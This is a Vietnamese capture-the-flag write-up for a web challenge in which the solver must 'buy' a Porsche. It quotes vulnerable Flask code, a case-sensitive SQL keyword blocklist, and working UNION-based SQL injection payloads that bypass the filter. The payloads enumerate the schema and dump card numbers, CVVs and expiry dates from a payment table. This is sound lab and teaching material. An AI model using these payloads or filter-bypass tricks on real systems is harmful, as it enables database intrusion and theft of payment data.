# Porsche
## Recon
- Bài này yêu cầu mua 1 chiếc xe bất kì để nhận được flag.
- Trên trang web có các tính năng tìm kiếm xe, mua xe (có 3 bước `điền thông tin`->`review`->`điền thông tin thẻ`)
- Ở chức năng tìm kiếm, nó tìm kiếm thông qua giá trị của tham số `q` -> có thể có `SQLi`, vì thông thường `q` là tham số dùng để truy vấn trong DB.
- Sau khi test vài payload cơ bản như: `'`, `"`, `" -- -` thì có 3 kết quả khác nhau: `No vehicles match your search.`, `Something went wrong Search failed`, `Something went wrong Forbidden: Invalid characters detected`. -> có nghĩa là với những input trên đã có input gây ra lỗi, input bị detect kí tự lạ càng làm rõ việc bài này đang sử dụng blacklist cho các keyword dùng để khai thác `SQli`.
- Sau khi ngồi test 1 lúc thì author của bài đã up 1 phần source lên.
```py
def index():
    q = request.args.get("q", "")
    cars = []
    error = None

    if q:
        waf_error = waf_check(q)
        if waf_error:
            status = 403 if "Forbidden" in waf_error else 400
            return render_template("index.html", cars=[], q=q, error=waf_error), status

        sql = (
            "SELECT id, model, series, price, horsepower, image_url "
            "FROM cars "
            f"WHERE model LIKE '%{q}%' OR series LIKE '%{q}%'" #nối input trực tiếp vào query -> SQLi
        )
        try:
            conn = get_db()
            with conn.cursor() as cur:
                cur.execute(sql)
                cars = cur.fetchall()
            conn.close()
        except Exception:
            error = "Search failed"
    else:
        try:
            conn = get_db()
            with conn.cursor() as cur:
                cur.execute(
                    "SELECT id, model, series, price, horsepower, image_url "
                    "FROM cars ORDER BY price"
                )
                cars = cur.fetchall()
            conn.close()
        except Exception:
            error = "Could not load vehicles"

    return render_template("index.html", cars=cars, q=q, error=error)
```
- Nhìn vào đoạn code này thì nó bị `SQLi` do tham số `q` được nối trực tiếp vào câu truy vấn và ở trên trước khi input được đưa vào câu truy vấn nó được check bằng hàm `waf_check(q)`.

```py
BLOCKED_KEYWORDS = [
    "select",
    "union",
    "from",
    "where",
    "order",
    "group_concat",
    "information_schema",
]

QUERY_MAX_LENGTH = 200

def waf_check(q: str) -> str | None:
    if len(q) > QUERY_MAX_LENGTH:
        return "Search query too long"

    for kw in BLOCKED_KEYWORDS:
        if kw in q:
            return "Forbidden: Invalid characters detected"

    if " " in q:
        return "Forbidden: Invalid characters detected"

    if "--" in q:
        return "Forbidden: Invalid characters detected"

    return None

```
- Check len của `q` > 200.
- Dùng 1 for để check bên trong input có các keyword trong `BLOCKED_KEYWORDS` không, nhưng lại không sử dụng hàm `lower/upper` trước khi kiểm tra -> nên là viết in hoa lên là bypass được cái này.
- Ngoài ra còn check riêng `space` và `--`. `space` thì có thể dùng `/**/` để thay, vì đây là 1 dạng comment nên sql parser sẽ bỏ qua khi đọc query, còn để thay `--` thì dùng `#` cũng là 1 cách comment khác.

```py
@app.route("/checkout/<int:car_id>", methods=["POST"])
def checkout_pay(car_id):
    try:
        conn = get_db()
        with conn.cursor() as cur:
            cur.execute("SELECT * FROM cars WHERE id = %s", (car_id,))
            car = cur.fetchone()
        conn.close()
    except pymysql.err.OperationalError:
        abort(500)

    if not car:
        abort(404)

    holder = request.form.get("holder", "").strip().upper()
    number = re.sub(r"[\s\-]", "", request.form.get("number", ""))
    exp = request.form.get("exp", "").strip()
    cvv = request.form.get("cvv", "").strip()

    if not luhn_check(number):
        return render_template(
            "checkout.html", car=car, error="Invalid card number", success=None, flag=None
        )

    account = BANK.get(number)
    if not account:
        return render_template(
            "checkout.html",
            car=car,
            error="Card verification failed",
            success=None,
            flag=None,
        )

    if (
        account["holder"] != holder
        or account["exp"] != exp
        or account["cvv"] != cvv
    ):
        return render_template(
            "checkout.html",
            car=car,
            error="Card verification failed",
            success=None,
            flag=None,
        )

    price = int(car["price"])
    if account["balance"] < price:
        return render_template(
            "checkout.html",
            car=car,
            error="Payment declined — insufficient funds",
            success=None,
            flag=None,
        )

    return render_template(
        "checkout.html",
        car=car,
        error=None,
        success=f"Congratulations! Your Porsche {car['model']} has been purchased!",
        flag=FLAG,
    )
```
- Để lấy được flag phải bypass các kiều kiện kiểm tra về thông tin thẻ tín dụng và tiền trong tài khoản.
- Vậy cách giải bài này sẽ là dùng `SQLi` ở tính năng tìm kiếm để leak những thông tin của thẻ được lưu bên trong DB, rồi dùng những thông tin lấy được mua xe.
## Exploit
- Đầu tiên cần biết những thông tin được hiển thị ở cột nào.
- `payload`: `'/**/UNION/**/SELECT/**/1,2,3,4,5,6#`
- Chỉ có số 1 và 6 là không hiện ở đây.
<img width="260" height="349" alt="image" src="https://github.com/user-attachments/assets/7d1e824d-f434-4437-b5b1-e9bd3500443a" />

-------------------------------------

- Tiếp theo cần lấy tên của các bảng và cột.
- `payload`: `'/**/UNION/**/SELECT/**/1,2,3,GROUP_CONCAT(0x7c,schema_name,0x7c),5,6/**/FROM/**/INFORMATION_SCHEMA.SCHEMATA#`
- Payload này dùng `schema_name` và `INFORMATION_SCHEMA.SCHEMATA` sẽ lấy các `schemas ` có trên server rồi gộp chúng lại bằng `GROUP_CONCAT()`;
- `0x7c` là dấu `|` để phân cách các `schemas `(lúc thi do em viết sai chỗ nào đó nó bị lỗi và em nghĩ do `0x7c` nên em đổi qua khi tự khác, nhưng không phải do nó nên giờ em viết theo payload có trên github-nó chỉ là kí tự hiển thị không ảnh hưởng đến kết quả), `INFORMATION_SCHEMA.SCHEMATA`
- Mình lấy được `porsche_store` là schema dùng để lưu các bảng của bài này.
<img width="284" height="362" alt="image" src="https://github.com/user-attachments/assets/ba6e8aa8-92fa-45c5-bca6-96556eeba667" />

----------------------------------

- Tiếp theo là lấy tên bảng.
- `payload`: `'/**/UNION/**/SELECT/**/1,2,3,GROUP_CONCAT(0x7c,table_name,0x7C),5,6/**/FROM/**/INFORMATION_SCHEMA.TABLES/**/WHERE/**/TABLE_SCHEMA='porsche_store'#`
- Payload này sẽ lấy tất cả các bảng có trong schema `porsche_store`.
<img width="242" height="391" alt="image" src="https://github.com/user-attachments/assets/3a8eadf0-c277-411b-8b24-1085d47f2c8f" />

--------------------------------

- Lấy tên cột có trong bảng `payment_records`.
- `payload`: `'/**/UNION/**/SELECT/**/1,2,3,GROUP_CONCAT(0x7c,column_name,0x7C),5,6/**/FROM/**/INFORMATION_SCHEMA.COLUMNS/**/WHERE/**/TABLE_NAME='payment_records'#`
<img width="232" height="386" alt="image" src="https://github.com/user-attachments/assets/a666a78f-d9a7-40a4-83b9-b71fbf1c8fa1" />

---------------------------------------------------------------------

- Bây giờ cần lấy các thông tin của thẻ tín dụng: `card_number`, `cardholder_name`, `cvv`, `expiry_date`.
- Cần biết 5 cột nhưng chỉ hiển thị 4 cột nên trước tiên cần lấy `amount` và `cardholder_name` trước để xác định tài khoản nhiều tiền nhất.
- `payload`: `'/**/UNION/**/SELECT/**/1,amount,cardholder_name,cvv,expiry_date,6/**/FROM/**/payment_records#`
<img width="593" height="383" alt="image" src="https://github.com/user-attachments/assets/94e770ce-ddd0-48b6-a886-fed6a16eb6fe" />

-----------------

- `DIETER KRAUS` là tài khoản có nhiều tiền nhất. Tiếp tục lấy các giá trị cột còn lại để mua xe.
- `payload`:`'/**/UNION/**/SELECT/**/1,card_number,cardholder_name,cvv,expiry_date,6/**/FROM/**/payment_records#`
<img width="592" height="389" alt="image" src="https://github.com/user-attachments/assets/cb57254f-5e34-4751-9f36-e81a93858772" />

--------------------

- Lấy được thông tin thẻ rồi giờ thì chỉ cần nhập thông tin và mua xe bất kì là được flag.
<img width="426" height="382" alt="image" src="https://github.com/user-attachments/assets/8a627b5f-4f66-495c-ba34-08760aa8f40e" />

----------------------------------

- Nhấn mua để lấy flag.
<img width="472" height="337" alt="image" src="https://github.com/user-attachments/assets/534e7c19-b5c2-468e-aafb-35f845a66c56" />





